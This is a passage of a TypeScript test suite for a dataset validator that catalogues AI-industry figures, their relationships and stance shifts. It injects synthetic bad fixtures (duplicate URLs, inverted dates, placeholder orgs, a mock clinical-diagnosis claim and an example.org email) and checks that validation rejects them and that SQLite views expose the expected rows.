        'elon-musk',
        'mustafa-suleyman'
      ]
      const c12Placeholders = c12Ids.map(() => '?').join(',')
      const stats = db
        .query(
          `SELECT COUNT(*) AS cnt, COUNT(DISTINCT dossier_path) AS dist_dp, MIN(primary_source_count) AS min_src, SUM(CASE WHEN primary_org_id = 'other-industry' THEN 1 ELSE 0 END) AS placeholders FROM v_key_figures WHERE id IN (${c12Placeholders}) AND dossier_path LIKE 'content/people/figures/%.md'`
        )
        .get(...c12Ids) as { cnt: number; dist_dp: number; min_src: number; placeholders: number }
      expect(stats.cnt).toBe(23)
      expect(stats.dist_dp).toBe(23)
      expect(stats.min_src).toBeGreaterThanOrEqual(2)
      expect(stats.placeholders).toBe(0)
    } finally {
      db.close()
    }
  })

  test('Pass 4ar (P6.02): hard-fails on missing Cohort 3-4 slug, broken elon-musk bridge, <2 sources, placeholder org, dup URL, synthetic SHA, and non-src-p602 finding bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p602-neg-'))
    try {
      copyRepoToTmp(tmp)
      const figPath = join(tmp, 'data', 'people', 'figures.yaml')
      const origFig = readFileSync(figPath, 'utf-8')
      // Keep total key_figures length at 41 by renaming peter-wennink instead of deleting so Pass 4ar gate fires
      const mutatedFig = origFig
        .replace('- id: peter-wennink', '- id: test-placeholder-figure')
        .replace(
          'cohorts: [frontier_ai_leader, robotics_leader, capital_vc_broker]',
          'cohorts: [frontier_ai_leader, capital_vc_broker]'
        )
        .replace(
          /(- id: brett-adcock[\s\S]*?primary_source_ids:\s*\[)([^\]]+)\]/,
          (_m, head: string, inner: string) => `${head}${inner.split(',')[0]?.trim() ?? ''}]`
        )
        .replace(/(- id: lisa-su[\s\S]*?)primary_org_id:\s*amd/, '$1primary_org_id: other-industry')
      writeFileSync(figPath, mutatedFig, 'utf-8')

      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const existingUrl = String(srcRows[0]?.canonical_url ?? 'https://example.org/existing')
      const synthEntry: Record<string, unknown> = {
        source_id: 'src-p602-neg-test-fixture',
        source_kind: 'lab_blog',
        title: 'Synthetic P6.02 Negative Test Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: existingUrl,
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved-Metadata-Only',
        storage_mode: 'structured_digest_only',
        content_sha256: '',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      synthEntry.content_sha256 = createHash('sha256')
        .update(
          JSON.stringify({
            canonical_url: synthEntry.canonical_url,
            source_kind: synthEntry.source_kind,
            title: synthEntry.title,
            authors_or_org: synthEntry.authors_or_org,
            published_at: synthEntry.published_at
          })
        )
        .digest('hex')
      writeFileSync(srcPath, `${[...srcRows, synthEntry].map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Inject non-src-p602-* source_id bleed into P6.02 synthesis finding
      const findingsPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findingRows = readFileSync(findingsPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findingRows.map((row) => {
        if (row.step_id === 'P6.02' && Array.isArray(row.source_ids)) {
          return { ...row, source_ids: [...row.source_ids, 'src-p601-wiki-elon-musk'] }
        }
        return row
      })
      writeFileSync(findingsPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4ar Cohort 3-4 completeness violation: missing required figure "peter-wennink"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ar Cohort 3-4 bridge violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('brett-adcock') && e.message.includes('Pass 4ar Cohort 3-4 provenance violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('lisa-su') && e.message.includes('Pass 4ar non-placeholder org violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p602-neg-test-fixture') &&
            e.message.includes('Pass 4ar src-p602 provenance violation: duplicate canonical_url')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p602-neg-test-fixture') &&
            e.message.includes('Pass 4ar src-p602 zero-synthetic-JSON-SHA guard violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4ar Paper X P6.02 isolation violation: source_id "src-p601-wiki-elon-musk"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('v_key_figures covers 41 total figures including 16 dedicated Cohort 3-4 stewards with >=2 sources and elon-musk bridge', () => {
    const db = new Database(join(REPO_ROOT, 'dist', 'ai-research.sqlite'), { readonly: true })
    try {
      const total = db.query('SELECT COUNT(*) AS cnt FROM key_figures').get() as { cnt: number }
      expect(total.cnt).toBeGreaterThanOrEqual(41)
      const c34Ids = [
        'brett-adcock',
        'wang-xingxing',
        'peng-zhihui',
        'marc-raibert',
        'sergey-levine',
        'karol-hausman',
        'bernt-bornich',
        'jensen-huang',
        'morris-chang',
        'cc-wei',
        'christophe-fouquet',
        'peter-wennink',
        'hock-tan',
        'lisa-su',
        'ren-zhengfei',
        'chey-tae-won'
      ]
      const c34Placeholders = c34Ids.map(() => '?').join(',')
      const stats = db
        .query(
          `SELECT COUNT(*) AS cnt, COUNT(DISTINCT dossier_path) AS dist_dp, MIN(primary_source_count) AS min_src, SUM(CASE WHEN primary_org_id = 'other-industry' THEN 1 ELSE 0 END) AS placeholders FROM v_key_figures WHERE id IN (${c34Placeholders}) AND dossier_path LIKE 'content/people/figures/%.md'`
        )
        .get(...c34Ids) as { cnt: number; dist_dp: number; min_src: number; placeholders: number }
      expect(stats.cnt).toBe(16)
      expect(stats.dist_dp).toBe(16)
      expect(stats.min_src).toBeGreaterThanOrEqual(2)
      expect(stats.placeholders).toBe(0)
      const musk = db.query("SELECT cohorts, dossier_path FROM v_key_figures WHERE id = 'elon-musk'").get() as {
        cohorts: string
        dossier_path: string
      }
      expect(musk.cohorts.includes('robotics_leader')).toBe(true)
      expect(musk.dossier_path).toBe('content/people/figures/elon-musk.md')
    } finally {
      db.close()
    }
  })

  test('Pass 4as (P6.03): hard-fails on missing Cohort 5-7 slug, broken mark-zuckerberg bridge, <2 sources, placeholder org, dup URL, synthetic SHA, and non-src-p603 finding bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p603-neg-'))
    try {
      copyRepoToTmp(tmp)
      const figPath = join(tmp, 'data', 'people', 'figures.yaml')
      const origFig = readFileSync(figPath, 'utf-8')
      // Keep total key_figures length at 59 by renaming daniel-gross instead of deleting so Pass 4as gate fires
      const mutatedFig = origFig
        .replace('- id: daniel-gross', '- id: test-placeholder-cohort57')
        .replace('cohorts: [frontier_ai_leader, hyperscaler_allocator]', 'cohorts: [frontier_ai_leader]')
        .replace(
          /(- id: andy-jassy[\s\S]*?primary_source_ids:\s*\[)([^\]]+)\]/,
          (_m, head: string, inner: string) => `${head}${inner.split(',')[0]?.trim() ?? ''}]`
        )
        .replace(/(- id: vinod-khosla[\s\S]*?)primary_org_id:\s*khosla-ventures/, '$1primary_org_id: other-industry')
      writeFileSync(figPath, mutatedFig, 'utf-8')

      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const existingUrl = String(srcRows[0]?.canonical_url ?? 'https://example.org/existing')
      const synthEntry: Record<string, unknown> = {
        source_id: 'src-p603-neg-test-fixture',
        source_kind: 'lab_blog',
        title: 'Synthetic P6.03 Negative Test Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: existingUrl,
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved-Metadata-Only',
        storage_mode: 'structured_digest_only',
        content_sha256: '',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      synthEntry.content_sha256 = createHash('sha256')
        .update(
          JSON.stringify({
            canonical_url: synthEntry.canonical_url,
            source_kind: synthEntry.source_kind,
            title: synthEntry.title,
            authors_or_org: synthEntry.authors_or_org,
            published_at: synthEntry.published_at
          })
        )
        .digest('hex')
      writeFileSync(srcPath, `${[...srcRows, synthEntry].map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Inject non-src-p603-* source_id bleed into P6.03 synthesis finding
      const findingsPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findingRows = readFileSync(findingsPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findingRows.map((row) => {
        if (row.step_id === 'P6.03' && Array.isArray(row.source_ids)) {
          return { ...row, source_ids: [...row.source_ids, 'src-p601-wiki-mark-zuckerberg'] }
        }
        return row
      })
      writeFileSync(findingsPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4as Cohort 5-7 completeness violation: missing required figure "daniel-gross"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4as Cohort 5-7 bridge violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('andy-jassy') && e.message.includes('Pass 4as Cohort 5-7 provenance violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('vinod-khosla') && e.message.includes('Pass 4as non-placeholder org violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p603-neg-test-fixture') &&
            e.message.includes('Pass 4as src-p603 provenance violation: duplicate canonical_url')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p603-neg-test-fixture') &&
            e.message.includes('Pass 4as src-p603 zero-synthetic-JSON-SHA guard violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4as Paper X P6.03 isolation violation: source_id "src-p601-wiki-mark-zuckerberg"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('v_key_figures covers 59 total figures including 20 dedicated Cohort 5-7 brokers/architects with >=2 sources and mark-zuckerberg bridge', () => {
    const db = new Database(join(REPO_ROOT, 'dist', 'ai-research.sqlite'), { readonly: true })
    try {
      const total = db.query('SELECT COUNT(*) AS cnt FROM key_figures').get() as { cnt: number }
      expect(total.cnt).toBe(59)
      const c57Ids = [
        'satya-nadella',
        'sundar-pichai',
        'andy-jassy',
        'larry-ellison',
        'masayoshi-son',
        'doug-ostrover',
        'marc-rowan',
        'reid-hoffman',
        'peter-thiel',
        'marc-andreessen',
        'vinod-khosla',
        'nat-friedman',
        'daniel-gross',
        'ian-hogarth',
        'beth-barnes',
        'gina-raimondo',
        'jake-sullivan',
        'david-sacks',
        'lina-khan',
        'margrethe-vestager'
      ]
      const c57Placeholders = c57Ids.map(() => '?').join(',')
      const stats = db
        .query(
          `SELECT COUNT(*) AS cnt, COUNT(DISTINCT dossier_path) AS dist_dp, MIN(primary_source_count) AS min_src, SUM(CASE WHEN primary_org_id = 'other-industry' THEN 1 ELSE 0 END) AS placeholders FROM v_key_figures WHERE id IN (${c57Placeholders}) AND dossier_path LIKE 'content/people/figures/%.md'`
        )
        .get(...c57Ids) as { cnt: number; dist_dp: number; min_src: number; placeholders: number }
      expect(stats.cnt).toBe(20)
      expect(stats.dist_dp).toBe(20)
      expect(stats.min_src).toBeGreaterThanOrEqual(2)
      expect(stats.placeholders).toBe(0)
      const distAll = db
        .query(
          "SELECT COUNT(DISTINCT dossier_path) AS cnt FROM v_key_figures WHERE dossier_path LIKE 'content/people/figures/%.md'"
        )
        .get() as { cnt: number }
      expect(distAll.cnt).toBe(59)
      const zuck = db.query("SELECT cohorts, dossier_path FROM v_key_figures WHERE id = 'mark-zuckerberg'").get() as {
        cohorts: string
        dossier_path: string
      }
      expect(zuck.cohorts.includes('hyperscaler_allocator')).toBe(true)
      expect(zuck.dossier_path).toBe('content/people/figures/mark-zuckerberg.md')
    } finally {
      db.close()
    }
  })

  test('Pass 4at (P6.04): hard-fails on self-loop, inverted years, duplicate triple, unsorted symmetric pair, Goldwater/PII leak, coverage floor, dup URL/synthetic SHA, and non-src-p604 finding bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p604-neg-'))
    try {
      copyRepoToTmp(tmp)
      const relPath = join(tmp, 'data', 'people', 'relationships.jsonl')
      const baseRelLines = readFileSync(relPath, 'utf-8').trim().split('\n').filter(Boolean)
      const firstLine = baseRelLines[0]
      if (!firstLine) throw new Error('Expected non-empty relationships.jsonl in negative test')
      const firstValid = JSON.parse(firstLine) as Record<string, unknown>
      const validSrcId = String(firstValid.source_id)
      const negEdges: Record<string, unknown>[] = [
        {
          ...firstValid,
          edge_id: 'rel-neg-self-loop',
          source_figure_id: 'sam-altman',
          target_figure_id: 'sam-altman',
          relation_type: 'lab_successor',
          summary: 'Negative test self-loop edge.'
        },
        {
          ...firstValid,
          edge_id: 'rel-neg-bad-years',
          source_figure_id: 'geoffrey-hinton',
          target_figure_id: 'ilya-sutskever',
          relation_type: 'lab_successor',
          start_year: 2024,
          end_year: 2015,
          summary: 'Negative test inverted chronology edge.'
        },
        {
          ...firstValid,
          edge_id: 'rel-neg-dup-triple'
        },
        {
          ...firstValid,
          edge_id: 'rel-neg-unsorted-cofounder',
          source_figure_id: 'sam-altman',
          target_figure_id: 'elon-musk',
          relation_type: 'cofounder',
          tension_or_alliance: 'alliance',
          start_year: 2015,
          end_year: 2018,
          summary: 'Negative test unsorted cofounder pair.',
          source_id: validSrcId
        },
        {
          ...firstValid,
          edge_id: 'rel-neg-unsorted-coalition',
          source_figure_id: 'yoshua-bengio',
          target_figure_id: 'geoffrey-hinton',
          relation_type: 'policy_coalition',
          tension_or_alliance: 'alliance',
          start_year: 2023,
          end_year: null,
          summary: 'Negative test unsorted policy coalition pair.',
          source_id: validSrcId
        },
        {
          ...firstValid,
          edge_id: 'rel-neg-goldwater-clinical',
          source_figure_id: 'dario-amodei',
          target_figure_id: 'greg-brockman',
          relation_type: 'lab_successor',
          summary: 'Negative test armchair narcissistic personality disorder claim.',
          source_id: validSrcId
        },
        {
          ...firstValid,
          edge_id: 'rel-neg-pii-email',
          source_figure_id: 'daniela-amodei',
          target_figure_id: 'greg-brockman',
          relation_type: 'lab_successor',
          summary: 'Negative test private contact private.person@example.org leak.',
          source_id: validSrcId
        },
        {
          ...firstValid,
          edge_id: 'rel-neg-source-predates-start',
          source_figure_id: 'david-sacks',
          target_figure_id: 'jensen-huang',
          relation_type: 'lab_successor',
          tension_or_alliance: 'neutral_institutional',
          start_year: 2025,
          end_year: null,
          summary: 'Negative test source predating edge start_year.',
          source_id: 'src-p603-a16z-techno-optimist'
        }
      ]
      writeFileSync(relPath, `${[...baseRelLines, ...negEdges.map((r) => JSON.stringify(r))].join('\n')}\n`, 'utf-8')

      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const existingUrl = String(srcRows[0]?.canonical_url ?? 'https://example.org/existing')
      const synthEntry: Record<string, unknown> = {
        source_id: 'src-p604-neg-test-fixture',
        source_kind: 'lab_blog',
        title: 'Synthetic P6.04 Negative Test Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: existingUrl,
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved-Metadata-Only',
        storage_mode: 'structured_digest_only',
        content_sha256: '',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      synthEntry.content_sha256 = createHash('sha256')
        .update(
          JSON.stringify({
            canonical_url: synthEntry.canonical_url,
            source_kind: synthEntry.source_kind,
            title: synthEntry.title,
            authors_or_org: synthEntry.authors_or_org,
            published_at: synthEntry.published_at
          })
        )
        .digest('hex')
      writeFileSync(srcPath, `${[...srcRows, synthEntry].map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const findingsPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findingRows = readFileSync(findingsPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findingRows.map((row) => {
        if (row.step_id === 'P6.04' && Array.isArray(row.source_ids)) {
          return { ...row, source_ids: [...row.source_ids, 'src-p601-wiki-sam-altman'] }
        }
        return row
      })
      writeFileSync(findingsPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('rel-neg-self-loop') && e.message.includes('Pass 4at self-loop violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('rel-neg-bad-years') && e.message.includes('Pass 4at chronology violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('rel-neg-dup-triple') && e.message.includes('Pass 4at duplicate-triple violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('rel-neg-unsorted-cofounder') &&
            e.message.includes('Pass 4at symmetric-ordering violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('rel-neg-unsorted-coalition') &&
            e.message.includes('Pass 4at symmetric-ordering violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('rel-neg-goldwater-clinical') &&
            e.message.includes('Pass 4at Goldwater-Rule clinical-diagnosis violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('rel-neg-pii-email') &&
            e.message.includes('Pass 4at Goldwater-Rule PII guard violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('rel-neg-source-predates-start') &&
            e.message.includes('Pass 4at source-chronology violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p604-neg-test-fixture') &&
            e.message.includes('Pass 4at src-p604 provenance violation: duplicate canonical_url')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p604-neg-test-fixture') &&
            e.message.includes('Pass 4at src-p604 zero-synthetic-JSON-SHA guard violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4at Paper X P6.04 isolation violation: source_id "src-p601-wiki-sam-altman"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4at (P6.04): hard-fails on missing relation_type and <45 connected figures on >=60-edge clone', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p604-cov-'))
    try {
      copyRepoToTmp(tmp)
      const relPath = join(tmp, 'data', 'people', 'relationships.jsonl')
      const pairs: [string, string][] = [
        ['sam-altman', 'greg-brockman'],
        ['elon-musk', 'sam-altman'],
        ['dario-amodei', 'daniela-amodei'],
        ['ilya-sutskever', 'sam-altman'],
        ['geoffrey-hinton', 'ilya-sutskever'],
        ['yann-lecun', 'yoshua-bengio'],
        ['demis-hassabis', 'shane-legg'],
        ['demis-hassabis', 'mustafa-suleyman'],
        ['satya-nadella', 'sam-altman'],
        ['jensen-huang', 'satya-nadella']
      ]
      const relTypes = [
        'mentor_protege',
        'lab_successor',
        'board_governance_conflict',
        'litigation_adversary',
        'capital_investor',
        'supply_chain_dependency'
      ]
      const rows: string[] = []
      let idx = 0
      for (const [s, t] of pairs) {
        for (const rt of relTypes) {
          rows.push(
            JSON.stringify({
              edge_id: `rel-cov-${idx}`,
              source_figure_id: s,
              target_figure_id: t,
              relation_type: rt,
              start_year: 2020,
              end_year: null,
              tension_or_alliance: rt === 'board_governance_conflict' ? 'tension_or_schism' : 'alliance',
              summary: 'Synthetic coverage-floor negative fixture edge.',
              source_id: 'src-p601-wiki-sam-altman'
            })
          )
          idx += 1
        }
      }
      writeFileSync(relPath, `${rows.join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4at relation_type coverage violation: missing required relation_type "cofounder"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4at polarity coverage violation: missing required tension_or_alliance "neutral_institutional"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4at connected-figure floor violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('v_figure_relationships exposes enriched P6.04 columns matching figure_relationships row count', () => {
    const db = new Database(join(REPO_ROOT, 'dist', 'ai-research.sqlite'), { readonly: true })
    try {
      const cols = (db.query('PRAGMA table_info(v_figure_relationships)').all() as Array<{ name: string }>).map(
        (c) => c.name
      )
      for (const reqCol of [
        'edge_id',
        'source_full_name',
        'target_full_name',
        'source_primary_org_name',
        'target_primary_org_name',
        'is_cross_cohort',
        'source_kind',
        'source_canonical_url',
        'source_content_sha256'
      ]) {
        expect(cols.includes(reqCol), `v_figure_relationships missing column ${reqCol}`).toBe(true)
      }
      const tblCnt = (db.query('SELECT COUNT(*) AS cnt FROM figure_relationships').get() as { cnt: number }).cnt
      const viewCnt = (db.query('SELECT COUNT(*) AS cnt FROM v_figure_relationships').get() as { cnt: number }).cnt
      expect(viewCnt).toBe(tblCnt)
      expect(viewCnt).toBeGreaterThanOrEqual(70)
    } finally {
      db.close()
    }
  })

  test('Pass 4au (P6.05): hard-fails on chronology, temporal, dual-source, dup (fig,topic), Goldwater/PII, src-p605 provenance & finding isolation defects', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p605-neg-'))
    try {
      copyRepoToTmp(tmp)
      const shiftPath = join(tmp, 'data', 'people', 'stance-shifts.jsonl')
      writeFileSync(
        shiftPath,
        `${[
          JSON.stringify({
            shift_id: 'shift-neg-chrono',
            figure_id: 'sam-altman',
            topic: 'safety_vs_speed',
            earlier_date: '2025-05-01',
            earlier_stated_position: 'Public position dated after later date for negative test.',
            later_date: '2024-05-01',
            later_stated_or_revealed_position: 'Inverted chronology negative test fixture.',
            catalyst_event: 'Negative test catalyst.',
            revealed_action_alignment: 'reversed_or_diverged',
            source_ids: ['src-p601-wiki-sam-altman']
          }),
          JSON.stringify({
            shift_id: 'shift-neg-dup-and-future',
            figure_id: 'sam-altman',
            topic: 'safety_vs_speed',
            earlier_date: '2020-01-01',
            earlier_stated_position: 'Contains narcissistic personality disorder and contact test@example.com.',
            later_date: '2027-06-01',
            later_stated_or_revealed_position: 'Future date negative test fixture with dup source id.',
            catalyst_event: 'Future date negative fixture.',
            revealed_action_alignment: 'consistent',
            source_ids: ['src-p601-wiki-sam-altman', 'src-p601-wiki-sam-altman']
          }),
          JSON.stringify({
            shift_id: 'shift-neg-source-predates-later',
            figure_id: 'christophe-fouquet',
            topic: 'china_export_controls',
            earlier_date: '2024-04-24',
            earlier_stated_position: 'Public position dated on CEO appointment.',
            later_date: '2026-03-04',
            later_stated_or_revealed_position: 'Later date strictly exceeds both cited ASML 20-F filing dates.',
            catalyst_event: 'Negative test verifying Pass 4au max(source.published_at) >= later_date guard.',
            revealed_action_alignment: 'consistent',
            source_ids: ['src-p602-asml-20f-fy2024', 'src-asml-20f-fy2025']
          })
        ].join('\n')}\n`,
        'utf-8'
      )

      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const existingSrcs = readFileSync(srcPath, 'utf-8')
      const firstSrc = JSON.parse(existingSrcs.trim().split('\n')[0] ?? '{}') as { canonical_url?: string }
      const badRow = {
        source_id: 'src-p605-neg-test-fixture',
        source_kind: 'lab_blog',
        title: 'Synthetic Negative Source',
        authors_or_org: 'Test Org',
        published_at: '2025-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: firstSrc.canonical_url ?? 'https://example.com/dup',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved-Metadata-Only',
        storage_mode: 'structured_digest_only',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      const syntheticSha = createHash('sha256')
        .update(
          JSON.stringify({
            canonical_url: badRow.canonical_url,
            source_kind: badRow.source_kind,
            title: badRow.title,
            authors_or_org: badRow.authors_or_org,
            published_at: badRow.published_at
          })
        )
        .digest('hex')
      appendFileSync(srcPath, `${JSON.stringify({ ...badRow, content_sha256: syntheticSha })}\n`, 'utf-8')

      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      appendFileSync(
        findPath,
        `${JSON.stringify({
          finding_id: 'find-neg-p605-isolation',
          recorded_at: '2026-12-29',
          step_id: 'P6.05',
          finding_kind: 'cross_ring_paradox',
          title: 'Negative isolation fixture',
          rings: ['3B'],
          paper_ids: ['paper_7'],
          evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
          confidence_level: 'preliminary',
          headline_claim: 'Negative fixture testing Pass 4au source isolation lock.',
          quantitative_effect_summary: 'Synthetic fixture only (zero real rows).',
          baseline_or_prior_refuted: 'None (synthetic fixture).',
          counter_evidence_and_limits: 'Synthetic fixture only for negative unit test.',
          falsification_trigger: 'Refuted only if Pass 4au fails to reject bleed.',
          linked_mechanism_ids: ['mech-founder-concentration-governance-drift'],
          linked_blocker_ids: ['blk/verification-gap'],
          linked_regime_ids: ['regime-b-jagged-tool-ai'],
          source_ids: ['src-p601-wiki-sam-altman']
        })}\n`,
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au chronology violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au temporal sanity violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au dual-source violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au source_ids deduplication violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au duplicate (figure_id, topic) violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au Goldwater-Rule clinical-diagnosis violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4au Goldwater-Rule PII guard violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4au src-p605 provenance violation: duplicate canonical_url'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4au src-p605 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au Paper X P6.05 isolation violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('shift-neg-source-predates-later') &&
            e.message.includes('Pass 4au source-chronology violation')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4au (P6.05): hard-fails on missing topic, alignment, and <32 distinct figures on >=40-row clone', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p605-cov-'))
    try {
      copyRepoToTmp(tmp)
      const shiftPath = join(tmp, 'data', 'people', 'stance-shifts.jsonl')
      const figs = [
        'sam-altman',
        'greg-brockman',
        'elon-musk',
        'dario-amodei',
        'daniela-amodei',
        'ilya-sutskever',
        'geoffrey-hinton',
        'yoshua-bengio'
      ]
      const topics = [
        'open_vs_closed_weights',
        'nonprofit_vs_forprofit',
        'safety_vs_speed',
        'china_export_controls',
        'robotics_timelines',
        'labor_displacement'
      ]
      const rows: string[] = []
      let idx = 0
      for (const f of figs) {
        for (const t of topics) {
          rows.push(
            JSON.stringify({
              shift_id: `shift-cov-${idx}`,
              figure_id: f,
              topic: t,
              earlier_date: '2020-01-01',
              earlier_stated_position: 'Synthetic earlier position for coverage-floor negative test.',
              later_date: '2025-01-01',
              later_stated_or_revealed_position: 'Synthetic later position for coverage-floor negative test.',
              catalyst_event: 'Coverage floor test.',
              revealed_action_alignment: idx % 2 === 0 ? 'consistent' : 'evolved_openly',
              source_ids: ['src-p601-wiki-sam-altman', 'src-p601-wiki-yoshua-bengio']
            })
          )
          idx += 1
        }
      }
      writeFileSync(shiftPath, `${rows.join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4au topic coverage violation: missing required topic "regulatory_posture"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4au alignment coverage violation: missing required revealed_action_alignment "reversed_or_diverged"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4au distinct-figure floor violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('v_figure_stance_shifts exposes enriched P6.05 columns matching figure_stance_shifts row count', () => {
    const db = new Database(join(REPO_ROOT, 'dist', 'ai-research.sqlite'), { readonly: true })
    try {
      const cols = (db.query('PRAGMA table_info(v_figure_stance_shifts)').all() as Array<{ name: string }>).map(
        (c) => c.name
      )
      for (const reqCol of [
        'shift_id',
        'figure_id',
